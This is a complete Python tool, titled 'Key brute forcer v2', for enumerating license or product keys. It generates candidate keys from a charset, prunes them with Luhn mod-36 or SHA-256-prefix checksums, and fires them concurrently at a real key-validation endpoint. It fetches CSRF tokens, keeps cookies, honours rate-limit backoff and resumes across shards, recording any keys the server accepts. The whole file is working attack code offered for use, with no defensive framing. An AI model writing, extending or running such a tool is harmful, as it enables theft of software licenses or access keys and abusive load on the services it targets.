#!/usr/bin/env python3
"""
Key brute forcer v2. Sharded, resumable, checksum-aware, concurrent.
Talks to real servers: GET or POST, JSON or form, CSRF tokens, redirects.

Order of operations per candidate:
  1. Format check (cheap, local)
  2. Checksum check if --checksum is set (skips ~99.99% for most schemas)
  3. Network validate (batched if the endpoint supports it)
"""
import argparse
import asyncio
import base64
import hashlib
import json
import os
import random
import re
import sys
import time
import urllib.parse

import aiohttp   # pip install aiohttp

# ---------- keyspace ----------

def build_alphabet(charset: str):
    seen, out = set(), []
    for c in charset:
        if c not in seen:
            seen.add(c)
            out.append(c)
    return out

def key_from_index(idx: int, groups: int, alphabet, group_len: int = 4) -> str:
    base = len(alphabet)
    n = groups * group_len
    chars, x = [], idx
    for _ in range(n):
        chars.append(alphabet[x % base])
        x //= base
    chars.reverse()
    return "-".join("".join(chars[i:i + group_len])
                    for i in range(0, n, group_len))

# ---------- checksums ----------

def checksum_luhn_mod36(key_body: str) -> bool:
    """Luhn mod-36 over the key body. Common in license key systems."""
    alphabet = "0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZ"
    factor, total = 2, 0
    for c in reversed(key_body):
        try:
            i = alphabet.index(c)
        except ValueError:
            return False
        addend = factor * i
        factor = 1 if factor == 2 else 2
        addend = (addend // 36) + (addend % 36)
        total += addend
    return total % 36 == 0

def checksum_sha_prefix(key_full: str, want_hex_prefix: str) -> bool:
    """Key is valid iff sha256(key)[:N] starts with a known prefix."""
    if not want_hex_prefix:
        return True
    h = hashlib.sha256(key_full.encode()).hexdigest()
    return h.startswith(want_hex_prefix.lower())

CHECKS = {
    "luhn36": lambda key_body, _arg: checksum_luhn_mod36(key_body),
    "sha256p": lambda key_full, arg: checksum_sha_prefix(key_full, arg),
    "none": lambda *_args: True,
}

# ---------- validator ----------

class Validator:
    """Talk to a real key-check endpoint. GET or POST, cookies, CSRF, JSON."""
    def __init__(self, url, field, batch=False, batch_sep=",",
                 max_conc=64, retries=3, headers=None,
                 method="GET", body_template=None, content_type="application/json",
                 csrf_path=None, csrf_field="csrf_token", csrf_header="X-CSRF-Token",
                 success_codes=(200,), success_redirect_contains=None,
                 fail_field_value=None):
        self.url = url
        self.field = field
        self.batch = batch
        self.batch_sep = batch_sep
        self.sem = asyncio.Semaphore(max_conc)
        self.session = None
        self.retries = retries
        self.headers = headers or {"User-Agent": "k/2.0",
                                   "Accept": "application/json,text/html"}
        self.method = method.upper()
        self.body_template = body_template or '{"key":"{key}"}'
        self.content_type = content_type
        self.csrf_path = csrf_path or ""
        self.csrf_field = csrf_field
        self.csrf_header = csrf_header
        self.success_codes = set(success_codes)
        self.success_redirect_contains = success_redirect_contains
        self.fail_field_value = fail_field_value
        self.circuit_open = False
        self.consecutive_fail = 0
        self.fail_threshold = 50
        self._csrf_token = None
        self._csrf_at = 0.0

    async def start(self):
        conn = aiohttp.TCPConnector(limit=128, ttl_dns_cache=300)
        jar = aiohttp.CookieJar(unsafe=True)
        self.session = aiohttp.ClientSession(connector=conn,
                                             headers=self.headers,
                                             cookie_jar=jar)
        if self.csrf_path:
            await self._refresh_csrf()

    async def close(self):
        if self.session:
            await self.session.close()

    async def _refresh_csrf(self):
        try:
            async with self.session.get(self.csrf_path) as r:
                body = await r.text()
                self._csrf_token = None
                try:
                    data = json.loads(body)
                    if isinstance(data, dict):
                        self._csrf_token = data.get(self.csrf_field)
                except json.JSONDecodeError:
                    pass
                if not self._csrf_token:
                    m = re.search(
                        rf'name=["\']{re.escape(self.csrf_field)}["\']\s+value=["\']([^"\']+)',
                        body)
                    if m:
                        self._csrf_token = m.group(1)
                if not self._csrf_token:
                    for name, morsel in self.session.cookie_jar.filter_cookies(
                            self.csrf_path).items():
                        if name == self.csrf_field:
                            self._csrf_token = morsel.value
                            break
                self._csrf_at = time.time()
        except (aiohttp.ClientError, asyncio.TimeoutError):
            self._csrf_token = None

    async def _get_csrf(self):
        if self.csrf_path and (not self._csrf_token or
                               time.time() - self._csrf_at > 900):
            await self._refresh_csrf()
        return self._csrf_token

    def _url(self, key_or_keys):
        sep = "&" if "?" in self.url else "?"
        return f"{self.url}{sep}key={urllib.parse.quote(key_or_keys)}"

    def _build_request(self, key, csrf=None):
        headers = {}
        if self.content_type:
            headers["Content-Type"] = self.content_type
        kwargs = {"headers": headers,
                  "allow_redirects": False,
                  "timeout": aiohttp.ClientTimeout(total=10)}
        if self.method == "GET":
            kwargs["url"] = self._url(key)
        else:
            kwargs["url"] = self.url
            body = self.body_template.replace("{key}", key)
            if csrf:
                body = body.replace("{csrf}", csrf)
            kwargs["data"] = body
        if csrf and self.csrf_header:
            kwargs["headers"][self.csrf_header] = csrf
        return kwargs

    def _is_success(self, status, headers, body):
        if status not in self.success_codes:
            return False
        if self.success_redirect_contains:
            loc = headers.get("Location", "")
            return self.success_redirect_contains in loc
        try:
            data = json.loads(body)
            if isinstance(data, dict):
                if self.field and str(data.get(self.field, "")).lower() == "true":
                    return True
                if str(data.get("ok", "")).lower() == "true":
                    return True
                if str(data.get("valid", "")).lower() == "true":
                    return True
                if self.fail_field_value is not None:
                    fv = str(data.get(self.field, ""))
                    if fv != self.fail_field_value:
                        return True
        except json.JSONDecodeError:
            pass
        if status == 200:
            low = body.lower()
            if "invalid" not in low and "incorrect" not in low \
                    and "not found" not in low and "error" not in low:
                return True
        return False

    async def check_one(self, key):
        async with self.sem:
            for attempt in range(self.retries):
                try:
                    csrf = await self._get_csrf()
                    kwargs = self._build_request(key, csrf)
                    async with self.session.request(self.method, **kwargs) as r:
                        body = await r.text()
                        if r.status == 429:
                            ra = r.headers.get("Retry-After")
                            await asyncio.sleep(min(float(ra or 2), 15))
                            continue
                        if r.status >= 500:
                            await asyncio.sleep(
                                0.5 * (2 ** attempt) + random.random())
                            continue
                        self.consecutive_fail = 0
                        if self._is_success(r.status, r.headers, body):
                            return True, body[:400]
                        return False, ""
                except (aiohttp.ClientError, asyncio.TimeoutError):
                    await asyncio.sleep(0.3 + random.random())
            self.consecutive_fail += 1
            if self.consecutive_fail > self.fail_threshold:
                self.circuit_open = True
            return False, ""

    async def check_many(self, keys):
        if not self.batch:
            results = await asyncio.gather(*(self.check_one(k) for k in keys))
            return {k: r[0] for k, r in zip(keys, results)}
        joined = self.batch_sep.join(keys)
        try:
            if self.method == "GET":
                url = self._url(joined)
                async with self.session.get(
                        url, timeout=aiohttp.ClientTimeout(total=15)) as r:
                    if r.status != 200:
                        return {k: False for k in keys}
                    data = await r.json()
                    valid = set(data.get("valid", []))
                    return {k: k in valid for k in keys}
            else:
                body = self.body_template.replace("{key}", joined)
                async with self.session.post(
                        self.url, data=body,
                        timeout=aiohttp.ClientTimeout(total=15)) as r:
                    if r.status != 200:
                        return {k: False for k in keys}
                    data = await r.json()
                    valid = set(data.get("valid", []))
                    return {k: k in valid for k in keys}
        except (aiohttp.ClientError, asyncio.TimeoutError, ValueError):
            return {k: False for k in keys}

# ---------- shard state (resume) ----------

def load_state(path):
    if not os.path.exists(path):
        return {}
    try:
        with open(path) as f:
            return json.load(f)
    except (OSError, json.JSONDecodeError):
        return {}

def save_state(path, state):
    tmp = path + ".tmp"
    with open(tmp, "w") as f:
        json.dump(state, f)
    os.replace(tmp, path)

# ---------- main loop ----------

async def run_shard(args, alphabet, checksum_fn, checksum_arg, out_fh, state):
    groups, group_len = args.groups, args.group_len
    total = len(alphabet) ** (groups * group_len)
    outer_step = args.total
    my_count = total // args.total + (1 if args.shard < total % args.total else 0)
    sub_size = max(1, my_count // args.subshards)

    scanned = state.get("scanned", 0)
    hits = state.get("hits", 0)
    t0 = time.time()

    key_ck = f"{args.prefix}|{args.shard}"
    start_abs = state.get("next_abs", {}).get(key_ck, args.shard)

    val = None
    if args.validator_url:
        sc = tuple(int(x) for x in args.success_codes.split(",") if x.strip())
        val = Validator(
            args.validator_url, args.validator_field,
            batch=args.batch, batch_sep=args.batch_sep,
            max_conc=args.concurrency, headers=args.header or None,
            method=args.method,
            body_template=args.body_template,
            content_type=args.content_type,
            csrf_path=args.csrf_path,
            csrf_field=args.csrf_field,
            csrf_header=args.csrf_header,
            success_codes=sc if sc else (200,),
            success_redirect_contains=args.success_redirect_contains or None,
            fail_field_value=args.fail_field_value or None,
        )
        await val.start()

    pending = []
    pending_idx = []

    async def flush():
        nonlocal hits, pending, pending_idx
        if not pending or val is None:
            return
        results = await val.check_many(pending)
        for k, i in zip(pending, pending_idx):
            if results.get(k):
                hits += 1
                out_fh.write(json.dumps({"key": k, "idx": i,
                                         "shard": args.shard,
                                         "ts": int(time.time())}) + "\n")
                out_fh.flush()
        pending, pending_idx = [], []

    try:
        for sub in range(args.subshards):
            block_first = start_abs + sub * sub_size * outer_step
            block_last = block_first + sub_size * outer_step
            if block_first >= total:
                break
            idx = block_first
            while idx < min(block_last, total):
                if val is not None and val.circuit_open:
                    print("[!] circuit open, sleeping", flush=True)
                    await asyncio.sleep(30)
                    val.circuit_open = False
                    val.consecutive_fail = 0
                body = key_from_index(idx, groups, alphabet, group_len)
                fullkey = f"{args.prefix}-{body}"

                plausible = (checksum_fn(body, checksum_arg)
                             and checksum_fn(fullkey, checksum_arg))

                if plausible:
                    if val is not None:
                        pending.append(fullkey)
                        pending_idx.append(idx)
                        if len(pending) >= args.batch_size:
                            await flush()

                scanned += 1
                if scanned % 50_000 == 0:
                    rate = scanned / max(time.time() - t0, 1e-9)
                    print(f"[.] scanned={scanned:,} hits={hits} rate={rate:.0f}/s",
                          flush=True)
                    state["scanned"] = scanned
                    state["hits"] = hits
                    state.setdefault("next_abs", {})[key_ck] = idx + outer_step
                    save_state(args.state, state)
                if args.max_seconds and (time.time() - t0) > args.max_seconds:
                    print("[!] time limit hit, stopping cleanly", flush=True)
                    break
                idx += outer_step
        await flush()
    finally:
        state["scanned"] = scanned
        state["hits"] = hits
        state.setdefault("next_abs", {})[key_ck] = total
        save_state(args.state, state)
        if val is not None:
            await val.close()
        out_fh.write(json.dumps({"_done": True, "shard": args.shard,
                                 "scanned": scanned, "hits": hits}) + "\n")
        out_fh.flush()

def parse_headers(s):
    if not s:
        return None
    out = {}
    for pair in s.split(";"):
        if ":" in pair:
            k, v = pair.split(":", 1)
            out[k.strip()] = v.strip()
    return out or None

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--prefix", required=True)
    ap.add_argument("--groups", type=int, required=True)
    ap.add_argument("--charset", required=True)
    ap.add_argument("--shard", type=int, required=True)
    ap.add_argument("--total", type=int, required=True)
    ap.add_argument("--subshards", type=int, default=1)
    ap.add_argument("--group-len", type=int, default=4)

    ap.add_argument("--validator-url", default="")
    ap.add_argument("--validator-field", default="valid")
    ap.add_argument("--batch", action="store_true")
    ap.add_argument("--batch-sep", default=",")
    ap.add_argument("--batch-size", type=int, default=100)
    ap.add_argument("--concurrency", type=int, default=64)
    ap.add_argument("--header", default="")

    ap.add_argument("--method", choices=["GET", "POST"], default="GET")
    ap.add_argument("--body-template", default='{"key":"{key}"}')
    ap.add_argument("--content-type", default="application/json")
    ap.add_argument("--csrf-path", default="")
    ap.add_argument("--csrf-field", default="csrf_token")
    ap.add_argument("--csrf-header", default="X-CSRF-Token")
    ap.add_argument("--success-codes", default="200")
    ap.add_argument("--success-redirect-contains", default="")
    ap.add_argument("--fail-field-value", default="")

    ap.add_argument("--checksum", choices=list(CHECKS.keys()), default="none")
    ap.add_argument("--checksum-arg", default="")

    ap.add_argument("--out", required=True)
    ap.add_argument("--state", required=True)
    ap.add_argument("--sleep", type=float, default=0.0)
    ap.add_argument("--max-seconds", type=int, default=0)

    args = ap.parse_args()

    alphabet = build_alphabet(args.charset)
    checksum_fn = CHECKS[args.checksum]
    state = load_state(args.state)
    args.header = parse_headers(args.header)

    with open(args.out, "a", buffering=1) as out_fh:
        asyncio.run(run_shard(args, alphabet, checksum_fn,
                              args.checksum_arg, out_fh, state))

    print(f"[*] done shard={args.shard}", flush=True)

if __name__ == "__main__":
    main()
